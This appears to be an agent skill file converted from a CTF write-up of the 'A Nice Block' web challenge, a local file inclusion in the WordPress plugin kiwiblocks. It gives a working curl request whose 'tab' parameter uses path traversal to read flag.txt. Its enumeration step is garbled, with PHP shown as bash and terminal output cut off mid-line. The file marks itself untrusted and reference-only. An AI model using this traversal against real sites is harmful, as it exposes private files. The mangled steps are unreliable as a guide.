---
id: challenge-a-nice-block-a88eeb
name: A Nice Block
description: 20 solves / 100 points Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [a nice block, lfi, patchstack alliance ctf s 02 e 01, nice, block]
tools: [curl, file, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-6d7867bba179
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# A Nice Block

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-6d7867bba179.json` (`TECH-D1C7F6C61F1BA97C`)
**Source validation:** `imported`

## When to use

- A Nice Block
- lfi
- Patchstack Alliance CTF S 02 E 01

## Steps

### 1. Enumeration

In this challenge, we can download a file: Throughout this CTF, it's recommended that in all challenges we first look at what plugins/themes are installed. To automate this process, the challenge authors used GNU make and WP-CLI to set up the WordPress site. The Makefile located in path server-given/docker/wordpress/toolbox/Makefile: In here, this WordPress site has installed a plugin called kiwiblocks, which is located in path server-given/challenge-custom/kiwiblocks. To debug this plugin more

```bash
// Exit if accessed directly.
if ( ! defined( 'ABSPATH' ) ) {
    exit;
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/A-Nice-Block)-[2025.02.23|16:11:08(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/A-Nice-Block)-[2025.02.23|16:11:09(HKT)] └> unzip attachment.zip Archive: attachment.zip creating: server-given/ inflating: server-given/deploy.sh inflating: server-given/Makefile creating: server-given/challenge-custom/ extracting: server

### 2. Exploitation

Armed with the above information, we can get the flag via sending the following GET request: Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/A-Nice-Block)-[2025.02.24|18:58:45(HKT)]
└> curl --get http://{target_ip}:9100/wp-content/plugins/kiwiblocks/src/admin-panel/views/panel.php --data 'tab=../../../../../../../../../../../../flag.txt'
Kiwiblocks

    <REDACTED_FLAG>
```

## Placeholders to review

`ABSPATH`, `S02E01`, `HKT`, `REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
